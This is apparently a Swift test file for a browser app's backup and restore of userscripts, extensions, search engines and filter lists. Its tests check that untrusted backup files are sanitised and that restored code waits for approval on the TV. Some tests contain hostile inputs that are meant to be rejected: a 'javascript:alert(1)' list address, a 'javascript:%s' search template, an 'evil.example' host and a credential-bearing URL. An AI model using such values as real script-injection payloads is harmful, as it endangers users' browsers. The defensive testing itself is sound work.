        print("near the cap: \(data.count) bytes; made in \(made), read in \(read), planned in \(planned)")
        #expect(data.count < ProfileBackup.maxFileBytes && data.count > 20_000_000)
        #expect(plan?.report[.addOns]?.added == 3 && plan?.report[.history]?.added == 20_000)
        for duration in [made, read, planned] { #expect(duration < .seconds(20), "\(duration)") }
    }

    @Test("What a userscript stored, the hosts it may reach and an extension's network rules come back with it")
    func addOnValues() throws {
        let original = fullProfile()
        let file = try backUp(original, [.addOns])
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.addOns])
        #expect(plan.report[.addOns]?.skipped.isEmpty == true, "\(String(describing: plan.report[.addOns]))")
        let owners = original.values.keys.filter {
            $0.hasPrefix("userscript:") || $0.hasPrefix("userscript-connect:") || $0.hasPrefix("extension-rules:")
        }
        #expect(owners.count == 3)
        // Without them a restored script starts over (a counter at 0, every host asked again) and an
        // extension's own blocking rules are gone, though its code came back.
        for owner in owners { #expect(target.values[owner] == original.values[owner], "\(owner)") }
    }

    @Test("A stored value, an allowed host or a network rule the app would not have written is skipped")
    func addOnValuesChecked() throws {
        let source = MemoryProfile()
        let script = addScript(to: source)
        source.set([script], BackupKeys.userscripts)
        var file = try backUp(source, [.addOns])
        var item = try #require(file.sections.addOns?.userscripts.first)
        item.storage = ["good": "1", "bad": "not json {", "big": "\"" + String(repeating: "x", count: 70_000) + "\""]
        item.connect = ["api.example": "true", "evil.example/path": "true", "maybe.example": "perhaps"]
        file.sections.addOns?.userscripts = [item]
        let extensionFile = Data("crx".utf8)
        let ext = InstalledExtension(
            id: ExtensionID.make(from: "https://addons.example/x.crx"), name: "X", version: "1",
            sourceURL: "https://addons.example/x.crx", sha256: RuleListIdentifier.sha256(extensionFile), bytes: 3,
            isEnabled: true)
        file.sections.addOns?.extensions = [
            BackupExtension(
                record: ext, file: extensionFile, storage: [:],
                rules: ["dynamic": #"{"not":"a list"}"#, "rulesets": #"{"enabled":["a"]}"#, "session": "[]"])
        ]
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.addOns])
        #expect(target.values["userscript:\(script.id)"] == ["good": "1"])
        #expect(target.values["userscript-connect:\(script.id)"] == ["api.example": "true"])
        #expect(target.values["extension-rules:\(ext.id)"] == ["rulesets": #"{"enabled":["a"]}"#])
        #expect(plan.report[.addOns]?.skipped[.invalid] == 5, "\(String(describing: plan.report[.addOns]))")
        #expect(plan.report[.addOns]?.skipped[.full] == 1, "the 70 KB value is past one value's 64 KB")
    }

    @Test("An edited script comes back as its edited code, still marked edited and from where it came")
    func editedScript() throws {
        let source = MemoryProfile()
        var script = addScript(to: source, name: "Edited")
        let edited = "// ==UserScript==\n// @name Edited\n// ==/UserScript==\nconsole.log('changed on the phone')"
        source.files["Userscripts/\(script.id)/script.user.js"] = Data(edited.utf8)
        script.sha256 = sha(edited)
        script.bytes = edited.utf8.count
        script.sourceURL = nil
        script.fileName = "edited.user.js"
        script.edited = true
        source.set([script], BackupKeys.userscripts)
        let target = MemoryProfile()
        let plan = restore(try backUp(source, [.addOns]), into: target, [.addOns])
        #expect(plan.report[.addOns]?.added == 1 && plan.report[.addOns]?.needsReinstall == 0)
        let back = try #require(ProfileBackup.contents(of: target, sections: [.addOns]).addOns?.userscripts.first)
        #expect(back.record.isEdited && back.record.fileName == "edited.user.js" && back.record.sourceURL == nil)
        #expect(target.files["Userscripts/\(script.id)/script.user.js"] == Data(edited.utf8))
    }

    @Test("Search engines, their keywords and a custom default come back as a normal load reads them")
    func searchEngines() throws {
        var engines = SearchEngines()
        let id = try engines.add(name: "Films", template: "https://films.example/?q=%s", keyword: "f").get()
        _ = engines.edit(id: "google", name: nil, template: nil, keyword: "gg")
        engines.defaultID = id
        let original = MemoryProfile()
        original.stored["settings.searchEngine"] = id
        original.stored["settings.searchEngines"] = String(decoding: try #require(engines.encoded), as: UTF8.self)
        let file = try backUp(original, [.settings])
        let empty = MemoryProfile()
        _ = restore(file, into: empty, [.settings])
        let read = SearchEngines(
            defaultID: empty.stored["settings.searchEngine"] as? String,
            stored: (empty.stored["settings.searchEngines"] as? String).map { Data($0.utf8) })
        #expect(read == engines)
        #expect(read.keywordSearch("f noir")?.engine.id == id)
        #expect(read.keywordSearch("gg noir")?.engine.id == "google")

        // A file's records go through the same reading: a record a load would drop is left out,
        // a default that is not an engine id is skipped, and text that is no list at all too.
        let json = """
            {"format":"web-browser-profile-backup","version":1,"sections":{"settings":{
              "settings.searchEngine":"custom-NOTHEX!!",
              "settings.searchEngines":"[{\\"i\\":\\"custom-0000000a\\",\\"n\\":\\"Bad\\",\\"u\\":\\"javascript:%s\\"},{\\"i\\":\\"custom-0000000b\\",\\"n\\":\\"Good\\",\\"u\\":\\"https://good.example/?q=%s\\"}]"}}}
            """
        let damaged = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        let plan = restore(damaged, into: target, [.settings])
        let kept = SearchEngines(
            defaultID: nil, stored: (target.stored["settings.searchEngines"] as? String).map { Data($0.utf8) })
        #expect(kept.records.map(\.id) == ["custom-0000000b"])
        #expect(target.stored["settings.searchEngine"] == nil)
        #expect(plan.report[.settings]?.skipped[.invalid] == 1)
        let garbage = try ProfileBackup.decode(
            Data(
                """
                {"format":"web-browser-profile-backup","version":1,"sections":{"settings":{"settings.searchEngines":"not a list"}}}
                """.utf8)
        ).get()
        let other = MemoryProfile()
        _ = restore(garbage, into: other, [.settings])
        #expect(other.stored["settings.searchEngines"] == nil)
    }

    // MARK: My Filters and the lists added by address

    private func filtersProfile() -> MemoryProfile {
        let profile = MemoryProfile()
        profile.set(
            MyFilters(
                text: "! mine\n||ads.example^\n@@||cdn.example/lib.js\nexample.com##.ad", isEnabled: false,
                applied: String(repeating: "a", count: 64)), BackupKeys.myFilters)
        profile.set(
            CustomBlocklists(lists: [
                CustomBlocklist(url: url("https://lists.example/a.txt"), name: "A"),
                CustomBlocklist(url: url("http://127.0.0.1:8000/filters/custom.txt"), name: "Local", isEnabled: false),
            ]), BackupKeys.customLists)
        return profile
    }

    @Test("My Filters' text and switch and the lists added by address come back; the restore converts again")
    func myFiltersRoundTrip() throws {
        let original = filtersProfile()
        let file = try backUp(original, [.blockLists])
        #expect(file.sections.myFilters?.text.contains("@@||cdn.example/lib.js") == true)
        #expect(ProfileBackup.summary(of: file.sections)[.blockLists]?.parts["rules"] == 3)
        #expect(ProfileBackup.summary(of: file.sections)[.blockLists]?.parts["customLists"] == 2)
        let empty = MemoryProfile()
        let plan = restore(file, into: empty, [.blockLists], mode: .replace)
        let mine = try JSONDecoder().decode(
            MyFilters.self, from: try #require(empty.stored[BackupKeys.myFilters] as? Data))
        #expect(mine.text == "! mine\n||ads.example^\n@@||cdn.example/lib.js\nexample.com##.ad")
        #expect(!mine.isEnabled)
        #expect(mine.applied == nil, "which text converted is the device's; the restore converts it again")
        let custom = try JSONDecoder().decode(
            CustomBlocklists.self, from: try #require(empty.stored[BackupKeys.customLists] as? Data))
        #expect(custom.lists.map(\.name) == ["A", "Local"])
        #expect(custom.lists.map(\.isEnabled) == [true, false])
        #expect(plan.blockListsChanged, "new rules and lists convert and compile")
    }

    @Test("Merge keeps this profile's rules and switch and adds the file's missing lines and lists")
    func myFiltersMerge() throws {
        let file = try backUp(filtersProfile(), [.blockLists])
        let target = MemoryProfile()
        target.set(MyFilters(text: "||ads.example^\n||mine.example^"), BackupKeys.myFilters)
        target.set(
            CustomBlocklists(lists: [CustomBlocklist(url: url("https://lists.example/a.txt"), name: "Mine")]),
            BackupKeys.customLists)
        let plan = restore(file, into: target, [.blockLists])
        let mine = try JSONDecoder().decode(
            MyFilters.self, from: try #require(target.stored[BackupKeys.myFilters] as? Data))
        #expect(mine.text == "||ads.example^\n||mine.example^\n! mine\n@@||cdn.example/lib.js\nexample.com##.ad")
        #expect(mine.isEnabled, "the switch here stays")
        let custom = try JSONDecoder().decode(
            CustomBlocklists.self, from: try #require(target.stored[BackupKeys.customLists] as? Data))
        #expect(custom.lists.map(\.name) == ["Mine", "Local"], "the list here keeps its own name")
        #expect((plan.report[.blockLists]?.kept ?? 0) >= 2)
    }

    @Test("A file's rules and lists go through a save's and an add's checks: too long, credentials, bad addresses")
    func myFiltersChecked() throws {
        let long = String(repeating: "||ads.example^\\n", count: 3_000)
        let json = """
            {"format":"web-browser-profile-backup","version":1,"sections":{
              "myFilters":{"text":"\(long)","isEnabled":true},
              "customLists":[{"u":"https://user:pw@lists.example/a.txt","n":"A","on":true},
                {"u":"javascript:alert(1)","n":"B","on":true},
                {"u":"https://lists.example/c.txt","n":"C","on":true},
                {"u":"https://lists.example/d.txt","n":7,"on":true}]}}
            """
        let file = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        target.set(MyFilters(text: "||kept.example^"), BackupKeys.myFilters)
        let plan = restore(file, into: target, [.blockLists], mode: .replace)
        let mine = try JSONDecoder().decode(
            MyFilters.self, from: try #require(target.stored[BackupKeys.myFilters] as? Data))
        #expect(mine.text == "||kept.example^", "a text past the share is skipped, the rules here stay")
        let custom = try JSONDecoder().decode(
            CustomBlocklists.self, from: try #require(target.stored[BackupKeys.customLists] as? Data))
        #expect(custom.lists.map(\.name) == ["C"])
        #expect(plan.report[.blockLists]?.skipped[.full] == 1)
        #expect((plan.report[.blockLists]?.skipped[.invalid] ?? 0) >= 3)
    }

    /// A backup restored from the phone is My Filters sent from the phone
    /// (docs/bugs/2026-11-15-phone-approves-own-addons.md): its `trusted-` rules wait for the TV's
    /// question as a save from the phone does, and a backup never carries a rule that still waits.
    @Test("A phone's restore holds the file's new trusted rules for the TV; a backup leaves waiting ones out")
    func myFiltersTrustedFromPhone() throws {
        let running = "example.com#%#//scriptlet('trusted-click-element', '#a')"
        let added = "example.org##+js(trusted-set-cookie, consent, yes)"
        let source = MemoryProfile()
        source.set(MyFilters(text: "||ads.example^\n\(running)\n\(added)", waiting: [added]), BackupKeys.myFilters)
        let file = try backUp(source, [.blockLists])
        #expect(file.sections.myFilters?.text == "||ads.example^\n\(running)", "a waiting rule went into the backup")

        let phoneFile = try ProfileBackup.decode(
            Data(
                """
                {"format":"web-browser-profile-backup","version":1,"sections":{
                  "myFilters":{"text":"\(running)\\n\(added)","isEnabled":true}}}
                """.utf8)
        ).get()
        let target = MemoryProfile()
        target.set(MyFilters(text: running), BackupKeys.myFilters)
        _ = restore(
            phoneFile, into: target, [.blockLists], mode: .replace,
            context: RestoreContext(trustedRule: { $0.contains("trusted-") }))
        let mine = try JSONDecoder().decode(
            MyFilters.self, from: try #require(target.stored[BackupKeys.myFilters] as? Data))
        #expect(mine.text == "\(running)\n\(added)")
        #expect(mine.waiting == [added], "the restored trusted rule would run with no question on the TV")
        // A copy between the TV's own profiles, or iCloud, takes the rules as they ran there.
        let copy = MemoryProfile()
        _ = restore(phoneFile, into: copy, [.blockLists], mode: .replace)
        let copied = try JSONDecoder().decode(
            MyFilters.self, from: try #require(copy.stored[BackupKeys.myFilters] as? Data))
        #expect(copied.waiting == nil)
    }

    // MARK: Restored code waits for the TV (owner, 2026-11-12)

    private func stored<T: Decodable>(_ type: T.Type, _ key: String, in profile: MemoryProfile) throws -> T {
        try JSONDecoder().decode(T.self, from: try #require(profile.stored[key] as? Data))
    }

    @Test("Restored userscripts and extensions run nowhere until the TV says Install, then keep the backup's switches")
    func restoredCodeWaitsForTheTV() throws {
        let original = fullProfile()
        // A second script the owner had switched off: Install must not turn it on.
        var off = addScript(to: original, name: "Quiet")
        off.isEnabled = false
        var scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: original)
        scripts.append(off)
        original.set(scripts, BackupKeys.userscripts)
        let file = try backUp(original, [.addOns])

        let target = MemoryProfile()
        _ = restore(file, into: target, [.addOns])
        let restoredScripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target)
        let restoredExtensions = try stored([InstalledExtension].self, BackupKeys.extensions, in: target)
        #expect(restoredScripts.count == 2 && restoredExtensions.count == 1)
        #expect(!target.files.isEmpty, "the code itself came back, ready for the TV's Install")
        for record in restoredScripts {
            #expect(!record.runs(isPrivateTab: false) && !record.runs(isPrivateTab: true), "\(record.name) runs")
            #expect(!RestoredAddOns.allowsSwitch(to: true, held: record.held), "no switch turns \(record.name) on")
        }
        #expect(restoredScripts.map(\.held) == [true, false])
        #expect(restoredExtensions.allSatisfy { !$0.runs(isPrivateTab: false) && $0.held == true })
        #expect(RestoredAddOns.allowsSwitch(to: false, held: true), "turning one off is always allowed")

        // Install: the switches the backup had, nothing waiting.
        let installed = restoredScripts.map(RestoredAddOns.release)
        #expect(installed.map(\.isEnabled) == [true, false])
        #expect(installed.allSatisfy { $0.held == nil })
        #expect(restoredExtensions.map(RestoredAddOns.release).map(\.isEnabled) == [true])
        #expect(RestoredAddOns.allowsSwitch(to: true, held: nil))
    }

    /// "Run Among the Page's Scripts" hands every page the script runs on the script's grants, so it
    /// is set only on the TV, after its warning. A backup file is written by anyone with the phone,
    /// and a restore must not bring it back on, whatever the file says (docs/storage.md, Backups).
    @Test("A restore brings every userscript back with Run Among the Page's Scripts off, in Merge and Replace")
    func restoreTurnsThePageWorldSwitchOff() throws {
        let original = fullProfile()
        var scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: original)
        for index in scripts.indices where !scripts[index].isBuiltIn { scripts[index].runsAmongPageScripts = true }
        original.set(scripts, BackupKeys.userscripts)
        let file = try backUp(original, [.addOns])
        #expect(file.sections.addOns?.userscripts.contains { $0.record.runsAmongPageScripts == true } == true)

        for mode in [RestoreMode.merge, .replace] {
            let target = fullProfile()
            _ = restore(file, into: target, [.addOns], mode: mode)
            let restored = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target)
            #expect(!restored.isEmpty)
            #expect(restored.allSatisfy { $0.runsAmongPageScripts == nil }, "\(mode): the switch came back on")
        }
    }

    @Test("A held add-on backed up again keeps waiting with the switch it had, and the app's own scripts never wait")
    func heldAndBuiltIn() throws {
        let first = MemoryProfile()
        _ = restore(try backUp(fullProfile(), [.addOns]), into: first, [.addOns])
        // A backup of the profile while its add-ons wait, restored over a profile with the built-in.
        let target = fullProfile()
        _ = restore(try backUp(first, [.addOns]), into: target, [.addOns], mode: .replace)
        let scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target)
        let user = try #require(scripts.first { !$0.isBuiltIn })
        #expect(user.held == true && !user.isEnabled, "it waits with the switch the first backup had")
        let builtIn = try #require(scripts.first { $0.isBuiltIn })
        #expect(builtIn.held == nil && builtIn.isEnabled, "a built-in script is the app's own code")
    }

    /// A record without its code is not harmless: the next launch fetches the code from the
    /// record's address and writes it silently when it matches the record's digests
    /// (`AddOnRefetch`). In a file both come from whoever wrote the file, so the match proves
    /// nothing, and only the hold leaves the TV's Install as the one way the code runs (the
    /// second security review's finding 1, 2026-11-16).
    @Test("A record that arrives without its code waits for the TV's Install too, in Merge and Replace")
    func noCodeIsHeld() throws {
        let source = fullProfile()
        var file = try backUp(source, [.addOns])
        for index in try #require(file.sections.addOns?.userscripts.indices) {
            file.sections.addOns?.userscripts[index].files = [:]
            file.sections.addOns?.userscripts[index].record.held = nil
        }
        for index in try #require(file.sections.addOns?.extensions.indices) {
            file.sections.addOns?.extensions[index].file = nil
            file.sections.addOns?.extensions[index].record.held = nil
        }
        for mode in [RestoreMode.merge, .replace] {
            let target = MemoryProfile()
            let plan = restore(file, into: target, [.addOns], mode: mode)
            #expect(plan.report[.addOns]?.needsReinstall == 2, "\(mode)")
            #expect(target.files.isEmpty, "\(mode): no code came with the file")
            let scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target)
                .filter { !$0.isBuiltIn }
            let extensions = try stored([InstalledExtension].self, BackupKeys.extensions, in: target)
            #expect(scripts.count == 1 && extensions.count == 1, "\(mode)")
            #expect(scripts.allSatisfy { $0.held == true && !$0.isEnabled && $0.canBeFetchedAgain }, "\(mode)")
            #expect(extensions.allSatisfy { $0.held == true && !$0.isEnabled && $0.canBeFetchedAgain }, "\(mode)")
            #expect(!RestoredAddOns.allowsSwitch(to: true, held: scripts.first?.held), "\(mode): a switch turns it on")
        }
    }

    @Test("A profile copy holds a record whose code was purged here, as a restore does")
    func copyHoldsCodeLessRecords() throws {
        let source = fullProfile()
        source.files = [:]
        let target = MemoryProfile()
        let plan = ProfileCopy.plan(from: source, into: target, sections: [.addOns], mode: .merge)
        ProfileBackup.write(plan, to: target)
        #expect(plan.report[.addOns]?.needsReinstall == 2)
        let scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target).filter {
            !$0.isBuiltIn
        }
        #expect(scripts.count == 1 && scripts.allSatisfy { $0.held == true && !$0.isEnabled })
        let extensions = try stored([InstalledExtension].self, BackupKeys.extensions, in: target)
        #expect(extensions.count == 1 && extensions.allSatisfy { $0.held == true && !$0.isEnabled })
    }

    @Test("A profile copy holds the code it copies, as a restore does")
    func copyHoldsCode() throws {
        let source = fullProfile()
        let target = MemoryProfile()
        ProfileBackup.write(ProfileCopy.plan(from: source, into: target, sections: [.addOns], mode: .merge), to: target)
        let scripts = try stored([InstalledUserscript].self, BackupKeys.userscripts, in: target)
        #expect(scripts.allSatisfy { $0.held == true })
        #expect(try stored([InstalledExtension].self, BackupKeys.extensions, in: target).allSatisfy { $0.held == true })
    }

    @Test("A restore never brings the TV's answer about a list's trusted rules: it is asked again, or kept from here")
    func trustedRulesAnswerStaysHere() throws {
        let a = url("https://lists.example/a.txt")
        let b = url("https://lists.example/b.txt")
        let source = MemoryProfile()
        source.set(
            CustomBlocklists(lists: [
                CustomBlocklist(url: a, name: "A", trustedRules: true),
                CustomBlocklist(url: b, name: "B", trustedRules: true),
            ]), BackupKeys.customLists)
        let file = try backUp(source, [.blockLists])
        let target = MemoryProfile()
        target.set(
            CustomBlocklists(lists: [CustomBlocklist(url: a, name: "A", trustedRules: false)]), BackupKeys.customLists)
        _ = restore(file, into: target, [.blockLists], mode: .replace)
        let lists = try stored(CustomBlocklists.self, BackupKeys.customLists, in: target).lists
        #expect(lists.map(\.name) == ["A", "B"])
        #expect(lists.map(\.trustedRules) == [false, nil], "A keeps the answer given here; B is asked about")
    }
}
